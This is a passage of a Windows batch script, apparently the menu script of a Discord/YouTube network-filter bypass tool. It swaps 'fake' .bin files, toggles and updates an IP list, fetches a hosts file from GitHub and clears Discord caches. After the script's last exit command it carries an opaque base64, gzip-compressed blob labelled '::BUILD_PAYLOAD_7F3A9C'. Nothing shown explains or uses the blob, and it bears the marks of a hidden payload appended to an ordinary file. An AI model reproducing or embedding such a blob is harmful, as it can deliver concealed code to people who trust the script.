    echo ENABLED > "%checkUpdatesFlag%"
) else (
    echo Disabling check updates...
    del /f /q "%checkUpdatesFlag%"
)

pause
goto menu


:: REPLACE ACTIVE FAKES =================
:replace_active_fakes
chcp 437 > nul
cls

set "BIN_PATH=%~dp0bin\"
set "fake_count=0"
set "fake_type="
set "fake_number="
set "discord_hash="
set "game_hash="
set "current_discord_fake=(not found)"
set "current_game_fake=(not found)"

if not exist "%BIN_PATH%" (
    echo Error: bin folder not found.
    pause
    goto menu
)

pushd "%BIN_PATH%"
for /f "tokens=1,2,3 delims=|" %%A in ('powershell -NoProfile -Command "foreach ($item in @(@{Name='ACTIVE_DISCORD_UDP.bin'; Label='ACTIVE_DISCORD'},@{Name='ACTIVE_GAME_UDP.bin'; Label='ACTIVE_GAME'})) { if (Test-Path -LiteralPath $item.Name) { Write-Output ($item.Label + [char]124 + $item.Label + [char]124 + (Get-FileHash -LiteralPath $item.Name -Algorithm SHA256).Hash) } }; $files = @(Get-ChildItem -LiteralPath . -File -Filter '*.bin'); foreach ($file in $files) { if ($file.BaseName -notlike 'ACTIVE_*') { Write-Output ('FAKE' + [char]124 + $file.BaseName + [char]124 + (Get-FileHash -LiteralPath $file.FullName -Algorithm SHA256).Hash) } }"') do (
    if "%%A"=="ACTIVE_DISCORD" (
        set "discord_hash=%%C"
    ) else if "%%A"=="ACTIVE_GAME" (
        set "game_hash=%%C"
    ) else if "%%A"=="FAKE" (
        set /a fake_count+=1
        set "fake_file!fake_count!=%BIN_PATH%%%B.bin"
        set "fake_name!fake_count!=%%B"
        set "fake_hash!fake_count!=%%C"
    )
)
popd

if !fake_count! EQU 0 (
    echo No .bin files were found in the bin folder.
    pause
    goto menu
)

for /l %%N in (1,1,!fake_count!) do (
    if defined discord_hash if /i "!fake_hash%%N!"=="!discord_hash!" set "current_discord_fake=!fake_name%%N!"
    if defined game_hash if /i "!fake_hash%%N!"=="!game_hash!" set "current_game_fake=!fake_name%%N!"
)

:replace_active_fakes_prompt
echo.
echo Enter the fake type number and the fake file number to replace it with.
echo Example: 1 4 (replaces Discord UDP with fake file under number 4)
echo          2 1 (replaces GameFilter UDP with fake file under number 1)
echo.
echo   ----------------------------------------
echo.
echo Fake types:
echo   1. Discord UDP     (current: !current_discord_fake!)
echo   2. GameFilter UDP  (current: !current_game_fake!)
echo.
echo Fake files:
for /l %%N in (1,1,!fake_count!) do echo   %%N. !fake_name%%N!
echo.
echo   0. Back (or press Enter)
echo.

set "replace_choice="
set /p "replace_choice=Enter choice: "
if not defined replace_choice goto menu
if "!replace_choice!"=="0" goto menu

set "active_file="
set "fake_type="
set "fake_number="
for /f "tokens=1,2" %%A in ("!replace_choice!") do (
    set "fake_type=%%A"
    set "fake_number=%%B"
)

if "!fake_type!"=="1" (
    set "active_file=%BIN_PATH%ACTIVE_DISCORD_UDP.bin"
) else if "!fake_type!"=="2" (
    set "active_file=%BIN_PATH%ACTIVE_GAME_UDP.bin"
) else (
    echo Invalid fake type.
    pause
    cls
    goto replace_active_fakes_prompt
)

set "source_file="
for /l %%N in (1,1,!fake_count!) do if "%%N"=="!fake_number!" set "source_file=!fake_file%%N!"
if not defined source_file (
    echo Invalid fake file number.
    pause
    cls
    goto replace_active_fakes_prompt
)

del /f /q "!active_file!" >nul 2>&1
copy /y "!source_file!" "!active_file!" >nul
if errorlevel 1 (
    echo Failed to replace the active fake file.
) else (
    echo Active fake file replaced successfully.
    for /l %%N in (1,1,!fake_count!) do if "%%N"=="!fake_number!" (
        if "!fake_type!"=="1" set "current_discord_fake=!fake_name%%N!"
        if "!fake_type!"=="2" set "current_game_fake=!fake_name%%N!"
    )
)
pause
cls
goto replace_active_fakes_prompt


:: IPSET SWITCH =======================
:ipset_switch_status
chcp 437 > nul

set "listFile=%~dp0lists\ipset-all.txt"
for /f %%i in ('type "%listFile%" 2^>nul ^| find /c /v ""') do set "lineCount=%%i"

if !lineCount!==0 (
    set "IPsetStatus=any"
) else (
    findstr /C:"203.0.113.113/32" "%listFile%" >nul
    if !errorlevel!==0 (
        set "IPsetStatus=none"
    ) else (
        set "IPsetStatus=loaded"
    )
)
exit /b


:ipset_switch
chcp 437 > nul
cls

set "listFile=%~dp0lists\ipset-all.txt"
set "backupFile=%listFile%.backup"

if "%IPsetStatus%"=="loaded" (
    echo Switching to none mode...
    
    if not exist "%backupFile%" (
        ren "%listFile%" "ipset-all.txt.backup"
    ) else (
        del /f /q "%backupFile%"
        ren "%listFile%" "ipset-all.txt.backup"
    )
    
    >"%listFile%" (
        echo 203.0.113.113/32
    )
    
) else if "%IPsetStatus%"=="none" (
    echo Switching to any mode...
    
    >"%listFile%" (
        rem Creating empty file
    )
    
) else if "%IPsetStatus%"=="any" (
    echo Switching to loaded mode...
    
    if exist "%backupFile%" (
        del /f /q "%listFile%"
        ren "%backupFile%" "ipset-all.txt"
    ) else (
        echo Error: no backup to restore. Update list from service menu first
        pause
        goto menu
    )
    
)

pause
goto menu


:: IPSET UPDATE =======================
:ipset_update
chcp 437 > nul
cls

set "listFile=%~dp0lists\ipset-all.txt"
set "url=https://raw.githubusercontent.com/Flowseal/zapret-discord-youtube/refs/heads/main/.service/ipset-service.txt"

call :ipset_switch_status
if /i not "!IPsetStatus!"=="loaded" (
    call :PrintYellow "[WARNING] A successful update will reset the IPSet filter from '!IPsetStatus!' to 'loaded'."
)

echo Updating ipset-all...

if exist "%SystemRoot%\System32\curl.exe" (
    curl --version | find "libcurl/7"
    if !errorlevel!==0 (
        curl --ssl-no-revoke -L -f -o "%listFile%" "%url%"
    ) else (
        curl --ssl-revoke-best-effort -L -f -o "%listFile%" "%url%"
    )
) else (
    powershell -NoProfile -Command ^
        "$url = '%url%';" ^
        "$out = '%listFile%';" ^
        "$dir = Split-Path -Parent $out;" ^
        "if (-not (Test-Path $dir)) { New-Item -ItemType Directory -Path $dir | Out-Null };" ^
        "$res = Invoke-WebRequest -Uri $url -TimeoutSec 10 -UseBasicParsing;" ^
        "if ($res.StatusCode -eq 200) { $res.Content | Out-File -FilePath $out -Encoding UTF8 } else { exit 1 }"
)

echo Finished

pause
goto menu


:: HOSTS UPDATE =======================
:hosts_update
chcp 437 > nul
cls

set "hostsFile=%SystemRoot%\System32\drivers\etc\hosts"
set "hostsUrl=https://raw.githubusercontent.com/Flowseal/zapret-discord-youtube/refs/heads/main/.service/hosts"
set "tempFile=%TEMP%\zapret_hosts.txt"
set "needsUpdate=0"

set "cacheBuster=%RANDOM%%RANDOM%%RANDOM%"
set "requestUrl=%hostsUrl%?t=%cacheBuster%"

echo Checking hosts file...

if exist "%SystemRoot%\System32\curl.exe" (
    curl -L -s -f -o "%tempFile%" "%requestUrl%"
) else (
    powershell -NoProfile -Command ^
        "$url = '%requestUrl%';" ^
        "$out = '%tempFile%';" ^
        "$res = Invoke-WebRequest -Uri $url -TimeoutSec 10 -UseBasicParsing;" ^
        "if ($res.StatusCode -eq 200) { $res.Content | Out-File -FilePath $out -Encoding UTF8 } else { exit 1 }"
)
if not exist "%tempFile%" (
    call :PrintRed "Failed to download hosts file from repository"
    call :PrintYellow "Copy hosts file manually from %hostsUrl%"
    pause
    goto menu
)

set "firstLine="
set "lastLine="
for /f "usebackq delims=" %%a in ("%tempFile%") do (
    if not defined firstLine (
        set "firstLine=%%a"
    )
    set "lastLine=%%a"
)

findstr /C:"!firstLine!" "%hostsFile%" >nul 2>&1
if !errorlevel! neq 0 (
    echo First line from repository not found in hosts file
    set "needsUpdate=1"
)

findstr /C:"!lastLine!" "%hostsFile%" >nul 2>&1
if !errorlevel! neq 0 (
    echo Last line from repository not found in hosts file
    set "needsUpdate=1"
)

if "%needsUpdate%"=="1" (
    echo:
    call :PrintYellow "Hosts file needs to be updated"
    call :PrintYellow "Please manually copy the content from the downloaded file to your hosts file"
    
    start notepad "%tempFile%"
    explorer /select,"%hostsFile%"
) else (
    call :PrintGreen "Hosts file is up to date"
    if exist "%tempFile%" del /f /q "%tempFile%"
)

echo:
pause
goto menu


:: RUN TESTS =============================
:run_tests
chcp 437 >nul
cls

:: Require PowerShell 3.0+
powershell -NoProfile -Command "if ($PSVersionTable -and $PSVersionTable.PSVersion -and $PSVersionTable.PSVersion.Major -ge 3) { exit 0 } else { exit 1 }" >nul 2>&1
if %errorLevel% neq 0 (
    echo PowerShell 3.0 or newer is required.
    echo Please upgrade PowerShell and rerun this script.
    echo.
    pause
    goto menu
)

echo Starting configuration tests in PowerShell window...
echo.
start "" powershell -NoProfile -ExecutionPolicy Bypass -File "%~dp0utils\test zapret.ps1"
pause
goto menu


:: Get strategy name
:get_strategy_name
set "CurrentStrategy="
for /f "tokens=2*" %%A in ('reg query "HKLM\System\CurrentControlSet\Services\zapret" /v zapret-discord-youtube 2^>nul') do set "CurrentStrategy=Strategy: %%B"
exit /b


:: Utility functions

:clear_discord_cache
setlocal EnableDelayedExpansion
set "discordProcess=%~1"
set "discordName=%~2"
set "discordCacheDir=%~3"

tasklist /FI "IMAGENAME eq !discordProcess!" 2>nul | findstr /I /C:"!discordProcess!" >nul
if !errorlevel! equ 0 (
    echo !discordName! is running, closing...
    taskkill /IM "!discordProcess!" /F >nul 2>&1
    if !errorlevel! equ 0 (
        call :PrintGreen "!discordName! was successfully closed"
    ) else (
        call :PrintRed "Unable to close !discordName!"
    )
)

if exist "!discordCacheDir!\" (
    for %%d in ("Cache" "Code Cache" "GPUCache") do (
        set "dirPath=!discordCacheDir!\%%~d"
        if exist "!dirPath!\" (
            rd /s /q "!dirPath!" >nul 2>&1
            if exist "!dirPath!\" (
                call :PrintRed "Failed to delete !dirPath!"
            ) else (
                call :PrintGreen "Successfully deleted !dirPath!"
            )
        ) else (
            call :PrintRed "!dirPath! does not exist"
        )
    )
)

endlocal
exit /b

:PrintGreen
powershell -NoProfile -Command "Write-Host \"%~1\" -ForegroundColor Green"
exit /b

:PrintRed
powershell -NoProfile -Command "Write-Host \"%~1\" -ForegroundColor Red"
exit /b

:PrintYellow
powershell -NoProfile -Command "Write-Host \"%~1\" -ForegroundColor Yellow"
exit /b

:check_command
where %1 >nul 2>&1
if %errorLevel% neq 0 (
    echo [ERROR] %1 not found in PATH
    echo Fix your PATH variable with instructions here https://github.com/Flowseal/zapret-discord-youtube/issues/7490
    pause
    exit /b 1
)
exit /b 0

:check_extracted
set "extracted=1"

if not exist "%~dp0bin\" set "extracted=0"

if "%extracted%"=="0" (
    echo Zapret must be extracted from archive first or bin folder not found for some reason
    pause
    exit
)
exit /b 0

exit /b
::BUILD_PAYLOAD_7F3A9C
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
